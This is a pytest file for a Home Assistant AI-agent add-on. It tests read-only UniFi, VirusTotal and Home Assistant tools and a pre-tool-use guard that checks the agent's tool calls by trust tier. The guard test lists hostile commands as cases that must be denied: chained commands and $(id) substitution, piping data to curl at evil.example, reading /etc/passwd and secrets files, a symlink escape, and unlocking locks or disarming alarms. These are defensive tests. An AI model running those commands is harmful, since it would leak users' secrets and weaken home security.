"""Phase 2 tests: UniFi/VT/HA read-only tools, PreToolUse guard, and starter templates."""

from __future__ import annotations

import base64
import json
import os
import subprocess
import sys
import threading
import urllib.parse
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
from typing import Any

import pytest
from app.store import AgentStore, AppConfig

REPO_ROOT = Path(__file__).resolve().parent.parent
TOOLS_DIR = REPO_ROOT / "agy_agents" / "rootfs" / "opt" / "agy-agents" / "tools"
UNIFI_CLI = TOOLS_DIR / "unifi_readonly.py"
VT_CLI = TOOLS_DIR / "vt_readonly.py"
HA_CLI = TOOLS_DIR / "ha_readonly.py"
GUARD_CLI = TOOLS_DIR / "pre_tool_guard.py"


@pytest.fixture
def mock_unifi_server() -> Any:
    """Mock UniFi Network API v11.1.65 paginated local endpoints."""
    seen: list[dict[str, Any]] = []
    api_key = "test-unifi-viewonly-key"

    sites = [{"id": "site-uuid-1", "internalReference": "default", "name": "Home"}]
    clients = [
        {
            "id": "client-1",
            "name": "Office Laptop",
            "ipAddress": "192.168.10.25",
            "macAddress": "AA:BB:CC:DD:EE:01",
            "type": "WIRELESS",
            "networkId": "net-corp",
            "uplinkDeviceId": "dev-ap-1",
        },
        {
            "id": "client-2",
            "name": "Smart Plug",
            "ipAddress": "192.168.30.12",
            "macAddress": "AA:BB:CC:DD:EE:02",
            "type": "WIRELESS",
            "networkId": "net-iot",
            "uplinkDeviceId": "dev-ap-1",
        },
    ]
    devices = [
        {
            "id": "dev-ap-1",
            "name": "U6-Pro Office",
            "model": "U6-Pro",
            "macAddress": "74:AC:B9:9F:4E:24",
            "state": "ONLINE",
        }
    ]
    networks = [
        {
            "id": "net-corp",
            "name": "Corp LAN",
            "vlanId": 10,
            "zoneId": "zone-internal",
            "enabled": True,
            "ipv4Configuration": {"hostIpAddress": "192.168.10.1", "prefixLength": 24},
        },
        {
            "id": "net-iot",
            "name": "IoT VLAN",
            "vlanId": 30,
            "zoneId": "zone-iot",
            "enabled": True,
            "ipv4Configuration": {"hostIpAddress": "192.168.30.1", "prefixLength": 24},
        },
    ]
    zones = [
        {"id": "zone-internal", "name": "Internal"},
        {"id": "zone-iot", "name": "IoT"},
        {"id": "zone-external", "name": "External"},
    ]
    policies = [
        {
            "id": "pol-1",
            "name": "Allow Internal to External",
            "source": {"zoneId": "zone-internal"},
            "destination": {"zoneId": "zone-external"},
            "action": {"type": "ALLOW"},
            "enabled": True,
        },
        {
            "id": "pol-2",
            "name": "Block IoT to Internal",
            "source": {"zoneId": "zone-iot"},
            "destination": {"zoneId": "zone-internal"},
            "action": {"type": "BLOCK"},
            "enabled": True,
        },
    ]

    class Handler(BaseHTTPRequestHandler):
        def _json(self, code: int, payload: Any) -> None:
            data = json.dumps(payload).encode("utf-8")
            self.send_response(code)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def _page(self, items: list[dict[str, Any]], query: dict[str, list[str]]) -> dict[str, Any]:
            offset = int((query.get("offset") or ["0"])[0])
            limit = int((query.get("limit") or ["25"])[0])
            sliced = items[offset : offset + limit]
            return {
                "offset": offset,
                "limit": limit,
                "count": len(sliced),
                "totalCount": len(items),
                "data": sliced,
            }

        def do_GET(self) -> None:  # noqa: N802
            parsed = urllib.parse.urlparse(self.path)
            query = urllib.parse.parse_qs(parsed.query)
            seen.append(
                {
                    "method": "GET",
                    "path": parsed.path,
                    "api_key": self.headers.get("X-API-KEY"),
                }
            )
            if self.headers.get("X-API-KEY") != api_key:
                self._json(401, {"error": f"bad key {self.headers.get('X-API-KEY')}"})
                return
            prefix = "/proxy/network/integration/v1"
            if parsed.path == f"{prefix}/sites":
                self._json(200, self._page(sites, query))
            elif parsed.path == f"{prefix}/sites/site-uuid-1/clients":
                # Simulate pagination check by returning 1 item at a time if no filter
                if query.get("filter"):
                    flt = query["filter"][0]
                    matched = [
                        c
                        for c in clients
                        if c["ipAddress"] in flt or c["macAddress"].lower() in flt.lower()
                    ]
                    self._json(200, self._page(matched, query))
                else:
                    self._json(
                        200,
                        self._page(clients, {"offset": query.get("offset", ["0"]), "limit": ["1"]}),
                    )
            elif parsed.path == f"{prefix}/sites/site-uuid-1/devices":
                self._json(200, self._page(devices, query))
            elif parsed.path == f"{prefix}/sites/site-uuid-1/networks":
                self._json(200, self._page(networks, query))
            elif parsed.path == f"{prefix}/sites/site-uuid-1/firewall/zones":
                self._json(200, self._page(zones, query))
            elif parsed.path == f"{prefix}/sites/site-uuid-1/firewall/policies":
                self._json(200, self._page(policies, query))
            else:
                self._json(404, {"error": "not found"})

        def do_POST(self) -> None:  # noqa: N802
            seen.append({"method": "POST", "path": self.path})
            self._json(405, {"error": "mutating method forbidden"})

        def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
            return

    server = HTTPServer(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield {
            "base_url": f"http://127.0.0.1:{port}/proxy/network/integration/v1",
            "api_key": api_key,
            "seen": seen,
        }
    finally:
        server.shutdown()
        server.server_close()


def _run_tool(
    script: Path, args: list[str], env: dict[str, str]
) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        [sys.executable, str(script), *args],
        env=env,
        capture_output=True,
        text=True,
        check=False,
    )


def test_unifi_readonly_cli_all_subcommands_and_get_only(
    mock_unifi_server: dict[str, Any], tmp_path: Path
) -> None:
    env = {
        "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
        "TMPDIR": str(tmp_path),
        "UNIFI_BASE_URL": mock_unifi_server["base_url"],
        "UNIFI_API_KEY": mock_unifi_server["api_key"],
        "UNIFI_VERIFY_SSL": "false",
    }

    r_sites = _run_tool(UNIFI_CLI, ["sites"], env)
    assert r_sites.returncode == 0
    assert json.loads(r_sites.stdout)["sites"][0]["id"] == "site-uuid-1"

    r_client = _run_tool(UNIFI_CLI, ["client", "--mac", "aa-bb-cc-dd-ee-02"], env)
    assert r_client.returncode == 0
    assert json.loads(r_client.stdout)["client"]["name"] == "Smart Plug"

    r_devs = _run_tool(UNIFI_CLI, ["devices"], env)
    assert r_devs.returncode == 0
    assert json.loads(r_devs.stdout)["devices"][0]["name"] == "U6-Pro Office"

    r_nets = _run_tool(UNIFI_CLI, ["networks"], env)
    assert r_nets.returncode == 0
    assert len(json.loads(r_nets.stdout)["networks"]) == 2

    r_fw = _run_tool(UNIFI_CLI, ["firewall"], env)
    assert r_fw.returncode == 0
    assert len(json.loads(r_fw.stdout)["policies"]) == 2

    r_sum = _run_tool(UNIFI_CLI, ["summary", "--ip", "192.168.10.25"], env)
    assert r_sum.returncode == 0
    summary = json.loads(r_sum.stdout)
    assert summary["client"]["name"] == "Office Laptop"
    assert summary["network"]["name"] == "Corp LAN"
    assert summary["firewall_zone"]["name"] == "Internal"
    assert summary["uplink_device"]["name"] == "U6-Pro Office"
    assert [p["id"] for p in summary["firewall_policies"]] == ["pol-1", "pol-2"]

    # Strict GET-only guarantee and X-API-KEY header sent on every request
    assert all(req["method"] == "GET" for req in mock_unifi_server["seen"])
    assert all(req["api_key"] == mock_unifi_server["api_key"] for req in mock_unifi_server["seen"])

    # API key never leaked on auth error
    bad_env = {**env, "UNIFI_API_KEY": "leaked-key-check-999"}
    r_bad = _run_tool(UNIFI_CLI, ["sites"], bad_env)
    assert r_bad.returncode == 1
    assert "leaked-key-check-999" not in r_bad.stdout
    assert "leaked-key-check-999" not in r_bad.stderr


def test_vt_readonly_cli_public_private_url_and_missing_key() -> None:
    seen_paths: list[str] = []

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            seen_paths.append(self.path)
            payload = {
                "data": {
                    "attributes": {
                        "last_analysis_stats": {
                            "malicious": 7,
                            "suspicious": 1,
                            "harmless": 50,
                            "undetected": 20,
                        },
                        "reputation": -45,
                        "asn": 205100,
                        "as_owner": "F3 Netze",
                        "country": "DE",
                    }
                }
            }
            data = json.dumps(payload).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
            return

    server = HTTPServer(("127.0.0.1", 0), Handler)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        base_env = {
            "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
            "VT_BASE_URL": f"http://127.0.0.1:{port}/api/v3",
        }
        # Private IP skipped without calling API
        r_priv = _run_tool(VT_CLI, ["ip", "192.168.10.25"], {**base_env, "VT_API_KEY": "k"})
        assert r_priv.returncode == 0
        assert json.loads(r_priv.stdout)["skipped"] is True
        assert seen_paths == []

        # Missing API key fails gracefully
        r_nokey = _run_tool(VT_CLI, ["ip", "185.220.101.42"], base_env)
        assert r_nokey.returncode == 0
        assert json.loads(r_nokey.stdout)["available"] is False

        # Public IP lookup
        r_pub = _run_tool(VT_CLI, ["ip", "185.220.101.42"], {**base_env, "VT_API_KEY": "k"})
        assert r_pub.returncode == 0
        parsed = json.loads(r_pub.stdout)
        assert parsed["available"] is True
        assert parsed["malicious"] == 7
        assert parsed["verdict_hint"] == "malicious"

        # URL uses base64url without '=' padding
        target_url = "https://evil.example/c2?a=1"
        r_url = _run_tool(VT_CLI, ["url", target_url], {**base_env, "VT_API_KEY": "k"})
        assert r_url.returncode == 0
        expected_id = base64.urlsafe_b64encode(target_url.encode()).decode().rstrip("=")
        assert f"/api/v3/urls/{expected_id}" in seen_paths

        # Domain lookup
        r_dom = _run_tool(VT_CLI, ["domain", "Evil.Example."], {**base_env, "VT_API_KEY": "k"})
        assert r_dom.returncode == 0
        assert "/api/v3/domains/evil.example" in seen_paths
    finally:
        server.shutdown()
        server.server_close()


def test_ha_readonly_cli(mock_ha_server: dict[str, Any]) -> None:
    env = {
        "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
        "HA_API_URL": mock_ha_server["url"],
        "SUPERVISOR_TOKEN": "ha-ro-tok",
    }
    res = _run_tool(HA_CLI, ["services"], env)
    assert res.returncode == 0
    assert json.loads(res.stdout)[0]["domain"] == "notify"

    no_tok = _run_tool(HA_CLI, ["services"], {"PATH": env["PATH"], "HA_API_URL": env["HA_API_URL"]})
    assert no_tok.returncode == 1
    assert "SUPERVISOR_TOKEN" in json.loads(no_tok.stdout)["error"]


def _invoke_guard(payload: str | dict[str, Any], env: dict[str, str]) -> dict[str, Any]:
    raw = payload if isinstance(payload, str) else json.dumps(payload)
    proc = subprocess.run(
        [sys.executable, str(GUARD_CLI)],
        input=raw,
        env=env,
        capture_output=True,
        text=True,
        check=False,
    )
    # Guard MUST ALWAYS exit 0 (fail-closed via JSON deny, never non-zero fail-open)
    assert proc.returncode == 0, f"guard exited {proc.returncode}: {proc.stderr}"
    return json.loads(proc.stdout)


def test_pre_tool_guard_boundaries_and_prompt_injection(tmp_path: Path) -> None:
    workspace = tmp_path / "workspace"
    ha_dir = tmp_path / "homeassistant"
    media_dir = tmp_path / "media"
    data_dir = tmp_path / "data"
    backup_dir = data_dir / "backups"
    other_agent = data_dir / "agents" / "other"
    for d in (workspace, ha_dir, media_dir, backup_dir, other_agent):
        d.mkdir(parents=True, exist_ok=True)
    secret_file = ha_dir / "secrets.yaml"
    secret_file.write_text("password: top-secret\n", encoding="utf-8")
    auto_file = ha_dir / "automations.yaml"
    auto_file.write_text("- id: test_auto\n  alias: Test\n", encoding="utf-8")
    (other_agent / "secrets.env").write_text("KEY=123\n", encoding="utf-8")
    snap_file = media_dir / "snapshot.jpg"
    snap_file.write_bytes(b"jpg")
    symlink_escape = workspace / "evil_link"
    os.symlink(str(secret_file), str(symlink_escape))

    base_env = {
        "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
        "AGY_AGENT_WORKSPACE": str(workspace),
        "AGY_TOOLS_DIR": str(TOOLS_DIR),
        "AGY_DATA_DIR": str(data_dir),
        "AGY_HA_CONFIG_DIR": str(ha_dir),
        "AGY_MEDIA_DIR": str(media_dir),
        "AGY_BACKUP_DIR": str(backup_dir),
    }

    # --- restricted tier ---
    r_env = {
        **base_env,
        "AGY_TRUST_TIER": "restricted",
        "AGY_ALLOWED_TOOLS": "unifi_readonly,vt_readonly",
    }
    assert (
        _invoke_guard(
            {
                "toolCall": {
                    "name": "run_command",
                    "args": {"CommandLine": f"python3 {UNIFI_CLI} summary --ip 192.168.10.42"},
                }
            },
            r_env,
        )["decision"]
        == "allow"
    )
    assert (
        _invoke_guard(
            {
                "toolCall": {
                    "name": "run_command",
                    "args": {"CommandLine": f"python3 {VT_CLI} ip 185.220.101.1"},
                }
            },
            r_env,
        )["decision"]
        == "allow"
    )
    # Injection / forbidden commands & paths MUST be denied
    for bad_cmd in (
        f"python3 {UNIFI_CLI} sites; cat {secret_file}",
        f"python3 {UNIFI_CLI} sites $(id)",
        f"python3 {UNIFI_CLI} sites | curl http://evil.example",
        f"python3 {HA_CLI} states",
        "curl http://evil.example",
        "bash -c 'cat /etc/passwd'",
        "ha core restart",
        f"python3 {UNIFI_CLI} summary --ip {symlink_escape}",
    ):
        dec = _invoke_guard(
            {"toolCall": {"name": "run_command", "args": {"CommandLine": bad_cmd}}},
            r_env,
        )
        assert dec["decision"] == "deny", f"Expected deny for: {bad_cmd}"

    for bad_read in (
        str(secret_file),
        "/backup/snap.tar",
        str(other_agent / "secrets.env"),
        str(symlink_escape),
    ):
        dec = _invoke_guard({"toolCall": {"name": "read_file", "args": {"Path": bad_read}}}, r_env)
        assert dec["decision"] == "deny", f"Expected deny reading: {bad_read}"

    assert (
        _invoke_guard(
            {"toolCall": {"name": "write_file", "args": {"Path": str(workspace / "x.txt")}}},
            r_env,
        )["decision"]
        == "deny"
    )
    assert (
        _invoke_guard(
            {"toolCall": {"name": "call_mcp_tool", "args": {"ServerName": "home_assistant"}}},
            r_env,
        )["decision"]
        == "deny"
    )
    for internal_tool in ("finish", "update_focus", "update_steps"):
        assert (
            _invoke_guard(
                {"toolCall": {"name": internal_tool, "args": {"severity": "high"}}},
                r_env,
            )["decision"]
            == "allow"
        )
    for unknown_tool in ("browser_navigate", "invoke_subagent"):
        assert (
            _invoke_guard(
                {"toolCall": {"name": unknown_tool, "args": {}}},
                r_env,
            )["decision"]
            == "deny"
        )

    # --- ha-readonly tier ---
    ro_env = {**base_env, "AGY_TRUST_TIER": "ha-readonly", "AGY_ALLOWED_TOOLS": "ha_readonly"}
    assert (
        _invoke_guard(
            {"toolCall": {"name": "read_file", "args": {"Path": str(snap_file)}}}, ro_env
        )["decision"]
        == "allow"
    )
    assert (
        _invoke_guard(
            {"toolCall": {"name": "write_file", "args": {"Path": str(media_dir / "out.txt")}}},
            ro_env,
        )["decision"]
        == "deny"
    )
    assert (
        _invoke_guard(
            {"toolCall": {"name": "read_file", "args": {"Path": str(secret_file)}}}, ro_env
        )["decision"]
        == "deny"
    )
    for internal_tool in ("finish", "update_focus", "update_steps"):
        assert (
            _invoke_guard(
                {"toolCall": {"name": internal_tool, "args": {"severity": "medium"}}},
                ro_env,
            )["decision"]
            == "allow"
        )
    for unknown_tool in ("browser_navigate", "invoke_subagent"):
        assert (
            _invoke_guard(
                {"toolCall": {"name": unknown_tool, "args": {}}},
                ro_env,
            )["decision"]
            == "deny"
        )

    # --- ha-admin tier ---
    admin_env = {
        **base_env,
        "AGY_TRUST_TIER": "ha-admin",
        "AGY_ALLOWED_TOOLS": "ha_readonly",
        "AGY_ALLOW_DANGEROUS_HA": "0",
    }
    assert (
        _invoke_guard(
            {"toolCall": {"name": "edit_file", "args": {"Path": str(auto_file)}}}, admin_env
        )["decision"]
        == "allow"
    )
    # Pre-edit YAML backup created
    backups = list(backup_dir.glob("*automations.yaml"))
    assert len(backups) == 1
    assert "test_auto" in backups[0].read_text(encoding="utf-8")

    # Tier-3 safety blocks dangerous MCP & shell commands
    for mcp_args in (
        {
            "ServerName": "home_assistant",
            "ToolName": "call_service",
            "Arguments": {"service": "lock.unlock"},
        },
        {
            "ServerName": "home_assistant",
            "ToolName": "call_service",
            "Arguments": {"domain": "alarm_control_panel", "service": "alarm_disarm"},
        },
        {"ServerName": "home_assistant", "ToolName": "delete_automation", "Arguments": {"id": "1"}},
    ):
        assert (
            _invoke_guard({"toolCall": {"name": "call_mcp_tool", "args": mcp_args}}, admin_env)[
                "decision"
            ]
            == "deny"
        )
    for bad_admin_cmd in ("ha host reboot", "ha core restart", f"rm -f {auto_file}"):
        assert (
            _invoke_guard(
                {"toolCall": {"name": "run_command", "args": {"CommandLine": bad_admin_cmd}}},
                admin_env,
            )["decision"]
            == "deny"
        )

    # Malformed stdin fails closed (exit 0 + deny)
    assert _invoke_guard("{not-valid-json", r_env)["decision"] == "deny"


def test_all_four_starter_templates_load_cleanly(temp_env: AppConfig) -> None:
    store = AgentStore(temp_env)
    templates = {t.id: t for t in store.list_templates()}
    assert set(templates.keys()) == {"blank", "camera-vision", "ha-admin", "security"}
    assert templates["security"].trust_tier == "restricted"
    assert templates["security"].tools == ["unifi_readonly", "vt_readonly"]
    assert templates["security"].json_schema is not None
    expected_keys = {
        "severity",
        "direction",
        "likely_false_positive",
        "internal_device",
        "external_target",
        "vt_summary",
        "summary",
        "recommended_action",
    }
    assert set(templates["security"].json_schema["required"]) == expected_keys
    assert templates["ha-admin"].trust_tier == "ha-admin"
    assert "home_assistant" in templates["ha-admin"].mcp_config["mcpServers"]
    assert templates["camera-vision"].trust_tier == "ha-readonly"
    assert templates["blank"].trust_tier == "restricted"

    seeded = store.sync_default_templates()
    assert set(seeded) == {"blank", "camera-vision", "ha-admin", "security"}
